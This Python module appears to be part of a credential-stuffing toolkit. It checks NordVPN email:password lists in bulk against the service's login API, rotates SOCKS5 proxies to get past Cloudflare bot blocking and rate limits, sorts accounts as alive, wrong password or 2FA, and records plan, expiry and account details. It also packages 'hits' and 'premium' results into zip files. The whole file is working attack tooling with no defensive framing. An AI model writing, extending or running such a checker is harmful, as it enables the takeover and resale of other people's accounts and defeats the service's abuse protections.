"""NordVPN checker — requests-only.

Route (app/Core API, nordvpn-linux): POST
api.nordvpn.com/v1/users/tokens {username,password} ->
token; GET /v1/users/services + /v1/users/current with
Authorization Bearer token:<token> (also Token/Basic
token: variants tried). Capture: VPN service plan,
expiry, DaysLeft, auto-renew, dedicated IP, service
username, email verified, member since, extra fields;
missing hidden.
2026-12-15 dummy: GET countries 200 via owned egress,
but POST tokens 403 Cloudflare HTML on every owned
egress (18081-18086) — classified bot_blocked/retrying,
password NOT proven wrong, never Bad. Premium ONLY on
explicit VPN service with future expiry; login alone =
plan unknown, never Free/stocked. 2FA/problem excluded.
"""
from __future__ import annotations
import base64, os, threading, time
import streamcheck as sc

SERVICE = "NordVPN"; EMOJI = "🏔️"; CMD = "nordvpn"
TV_CMD = "nordvpn"
BULK_CAP = 500; BULK_CONCURRENCY = 2; GATE_START = 1
BULK_DELAY_S = 1.0
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
API = "https://api.nordvpn.com"
parse_nordvpn_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength

def parse_nordvpn_cookies(data, filename=""):
    return sc.parse_cookies(data, filename, session_names=())
def extract_nordvpn_code(text): return None

_PROXIES = [p.strip() for p in os.environ.get(
    "NORD_PROXIES",
    "socks5h://127.0.0.1:18081,socks5h://127.0.0.1:18085,"
    "socks5h://127.0.0.1:18082,socks5h://127.0.0.1:18084,"
    "socks5h://127.0.0.1:18083,socks5h://127.0.0.1:18086"
).split(",") if p.strip()]
_bad_until = {}; _lock = threading.Lock(); _rr = [0]
def _proxy_order():
    now = time.time()
    with _lock:
        _rr[0] += 1
        start = _rr[0] % max(1, len(_PROXIES)); bad = dict(_bad_until)
    ordered = _PROXIES[start:] + _PROXIES[:start]
    good = [p for p in ordered if bad.get(p, 0) <= now]
    return good or ordered
def _mark_bad(proxy):
    if proxy:
        with _lock:
            _bad_until[proxy] = time.time() + 300

_HEADERS = {"User-Agent": "NordVPN/8.0 (Android)",
            "Accept": "application/json"}

def _session(proxy=None):
    return sc.make_session(API, API + "/", proxy=proxy)

def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}

_SENSITIVE = {"token", "password", "nordlynx_private_key",
              "private_key", "secret", "email", "mail"}

def _extra_fields(*bodies):
    parts = []
    def walk(obj, prefix="", depth=0):
        if depth > 4 or len(parts) >= 60:
            return
        if isinstance(obj, dict):
            for k, v in obj.items():
                key = "%s.%s" % (prefix, k) if prefix else str(k)
                if isinstance(v, (dict, list)):
                    walk(v, key, depth + 1)
                elif v not in (None, "", [], {}) and \
                        str(k).lower() not in _SENSITIVE:
                    if isinstance(v, str) and "@" in v:
                        continue
                    parts.append("%s: %s" % (key, str(v)[:80]))
        elif isinstance(obj, list):
            for i, v in enumerate(obj[:20]):
                walk(v, "%s[%d]" % (prefix, i), depth + 1)
    for b in bodies:
        walk(b)
    return ", ".join(parts[:60]) or None

def _services_list(bodies):
    out = []
    for b in bodies:
        if isinstance(b, list):
            out.extend(x for x in b if isinstance(x, dict))
        elif isinstance(b, dict):
            for k in ("services", "data", "items"):
                v = b.get(k)
                if isinstance(v, list):
                    out.extend(x for x in v
                               if isinstance(x, dict))
    return out

def build_capture(email, bodies, live_check=None):
    bodies = [b for b in bodies if isinstance(b, (dict, list))]
    dicts = [b for b in bodies if isinstance(b, dict)]
    services = _services_list(bodies)
    vpn = None
    for s in services:
        svc = s.get("service") if isinstance(
            s.get("service"), dict) else {}
        ident = str(svc.get("identifier") or
                    s.get("identifier") or "").lower()
        name = str(svc.get("name") or s.get("name") or "").lower()
        if ident in ("vpn", "nordvpn") or "vpn" in name:
            vpn = s
            break
    if vpn is None and services:
        vpn = services[0]
    svc = (vpn or {}).get("service") or {}
    if not isinstance(svc, dict):
        svc = {}
    plan = (svc.get("name") or (vpn or {}).get("name") or
            sc.deep(dicts[0], ("plan", "planName")) if dicts
            else None)
    if vpn and not plan:
        plan = "NordVPN"
    expiry_raw = None
    for src in (vpn or {},):
        for k in ("expires_at", "expiry", "expires", "valid_until",
                  "end_date", "current_period_end"):
            if src.get(k):
                expiry_raw = src[k]; break
    if not expiry_raw and dicts:
        expiry_raw = sc.deep(dicts[0], ("expires_at", "expiry",
                                        "subscription_expiry"))
    expiry = sc.fmt_date(expiry_raw) if expiry_raw else None
    days = sc.days_left(expiry) if expiry else None
    status = (vpn or {}).get("status") or (
        sc.deep(dicts[0], ("status",)) if dicts else None)
    status_l = str(status or "").lower()
    expired = True if (days is not None and days < 0) or \
        any(w in status_l for w in ("expired", "inactive",
                                    "ended", "cancelled")) \
        else None
    if days is not None and days >= 0 and vpn:
        is_premium = True
    elif expired or (services and not vpn):
        is_premium = False
    else:
        is_premium = None
    if expired:
        is_premium = False
    twofa = None
    if dicts and sc.deep(dicts[0], ("mfa_enabled",
                                    "two_factor_enabled")):
        twofa = True
    problem = True if any(w in status_l for w in (
        "banned", "suspended", "disabled", "locked",
        "restricted", "fraud")) else None
    dedicated = None
    for s in services:
        sv = s.get("service") or {}
        if isinstance(sv, dict) and "dedicated" in str(
                sv.get("identifier") or "").lower():
            dedicated = True
    cap = {
        "membership": ("Premium" if is_premium else
                       "Free" if is_premium is False else
                       "Plan unknown"),
        "plan": plan,
        "subscription_status": status,
        "active": True if is_premium else (
            False if expired else None),
        "is_premium": is_premium,
        "plan_active": True if is_premium else (
            False if expired else None),
        "plan_unknown": True if is_premium is None else None,
        "expiry": expiry,
        "days_left": days,
        "auto_renew": (vpn or {}).get("auto_renew") or (
            sc.deep(dicts[0], ("auto_renew", "recurring"))
            if dicts else None),
        "expired": expired,
        "twofa": twofa,
        "problem": problem,
        "services_count": len(services) or None,
        "dedicated_ip": dedicated,
        "email_masked": sc.mask_email(email),
        "email_verified": (sc.deep(dicts[0],
                                   ("email_verified", "verified"))
                           if dicts else None),
        "country": (sc.country_label(sc.deep(
            dicts[0], ("country_code", "country")))
            if dicts and sc.deep(dicts[0],
                                 ("country_code", "country"))
            else None),
        "member_since": sc.fmt_date(
            sc.deep(dicts[0], ("created_at", "member_since"))
            if dicts else None),
        "account_id": (sc.deep(dicts[0], ("id", "user_id"))
                       if dicts else None),
        "extra_fields": _extra_fields(*bodies),
        "login_route": "api.nordvpn.com/v1/users/tokens",
        "live_check": live_check,
        "checked_at": sc.checked_at(),
    }
    return {k: v for k, v in cap.items()
            if v not in (None, "", [], {})}

def _check_once(email, password, session=None):
    s = session or _session(_proxy_order()[0])
    try:
        resp = sc.request(
            s, "post", API + "/v1/users/tokens",
            json={"username": email, "password": password},
            headers=dict(_HEADERS), timeout=20)
    except Exception as exc:
        name = type(exc).__name__.lower()
        return _fail("network_timeout" if "timeout" in name
                     else "network_error",
                     "NordVPN login network error (%s)."
                     % type(exc).__name__, email)
    status = resp.status_code
    text = resp.text or ""
    text_l = text.lower()
    if status == 429:
        return _fail("rate_limited",
                     "NordVPN rate-limited (429).", email)
    if status in (401, 400, 422):
        if any(w in text_l for w in ("two factor", "mfa",
                                     "totp", "otp",
                                     "verification code")):
            cap = build_capture(email, [], live_check="2FA gate")
            cap["twofa"] = True
            return {"alive": True, "verdict": "twofa",
                    "detail": "NordVPN 2FA required.",
                    "email": email, "capture": cap, "token": None}
        if any(w in text_l for w in ("invalid", "incorrect",
                                     "wrong", "unauthorized",
                                     "credentials")):
            return _fail("wrong_password",
                         "NordVPN mail/password doesn't match.",
                         email)
    if status != 200:
        # 403 Cloudflare HTML etc: password NOT proven wrong.
        cls = sc.classify_error(SERVICE, status, text)
        if cls:
            return _fail(cls[0], cls[1], email)
        return _fail("bot_blocked",
                     "NordVPN login HTTP %s (blocked) — "
                     "password NOT proven wrong." % status, email)
    body = sc.resp_json(resp) or {}
    token = body.get("token") or sc.deep(body, ("token",))
    bodies, notes = [], ["token ok"]
    if token:
        auths = ["Bearer token:" + str(token),
                 "Token " + str(token),
                 "Basic " + base64.b64encode(
                     ("token:" + str(token)).encode()).decode()]
        for ep in ("/v1/users/services", "/v1/users/current"):
            for auth in auths:
                try:
                    r = sc.request(
                        s, "get", API + ep,
                        headers={**_HEADERS,
                                 "Authorization": auth},
                        timeout=15)
                except Exception:
                    break
                if r.status_code == 200:
                    try:
                        b = r.json()
                    except Exception:
                        b = None
                    if b:
                        bodies.append(b)
                        notes.append(ep.split("/")[-1] + " ok")
                    break
                if r.status_code not in (400, 401, 403):
                    break
    cap = build_capture(email, bodies, live_check="; ".join(notes))
    if cap.get("twofa") is True:
        return {"alive": True, "verdict": "twofa",
                "detail": "NordVPN 2FA enabled.",
                "email": email, "capture": cap, "token": None}
    if cap.get("problem") is True:
        return {"alive": True, "verdict": "problem",
                "detail": "NordVPN account problem.",
                "email": email, "capture": cap, "token": None}
    return {"alive": True, "verdict": "alive",
            "detail": "NordVPN login ok.", "email": email,
            "capture": cap, "token": None}

_ROTATE = ("rate_limited", "captcha", "bot_blocked",
           "network_error", "network_timeout", "geo_blocked")

def check_nordvpn_account(email, password, session=None):
    if session is not None:
        return _check_once(email, password, session=session)
    last = None
    for proxy in _proxy_order()[:3]:
        last = _check_once(email, password,
                           session=_session(proxy))
        if last.get("verdict") not in _ROTATE:
            return last
        _mark_bad(proxy)
    return last

def check_nordvpn_cookies(cookies, source_name=""):
    return _fail("unsupported",
                 "NordVPN cookie check not supported; "
                 "use mail:pass.")

def try_nordvpn_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported",
            "detail": "NordVPN has no TV code login."}

CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Status", "subscription_status"), ("Active", "active"),
    ("Premium", "is_premium"), ("Expiry", "expiry"),
    ("DaysLeft", "days_left"), ("AutoRenew", "auto_renew"),
    ("Expired", "expired"), ("2FA", "twofa"),
    ("Problem", "problem"),
    ("Services", "services_count"),
    ("Dedicated IP", "dedicated_ip"),
    ("Email", "email_masked"),
    ("Email verified", "email_verified"),
    ("Country", "country"), ("Member since", "member_since"),
    ("Extra fields", "extra_fields"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "days_left", "auto_renew"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "subscription_status", "active",
      "is_premium", "expiry", "days_left", "auto_renew",
      "expired")),
    ("Account", "user", "👤",
     ("email_masked", "email_verified", "country",
      "member_since", "services_count", "dedicated_ip",
      "twofa", "problem", "extra_fields", "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]

def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)

def format_nordvpn_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)

def format_nordvpn_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)

def format_nordvpn_progress(done, total, hits=0, premium=0,
                            free=0, failed=0, stage="checking",
                            skipped=0, elapsed_s=None,
                            last_hits=None, bad=None, errors=None,
                            on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)

def format_nordvpn_summary(results, total, meta=None,
                           stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)

def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)

def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)

def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
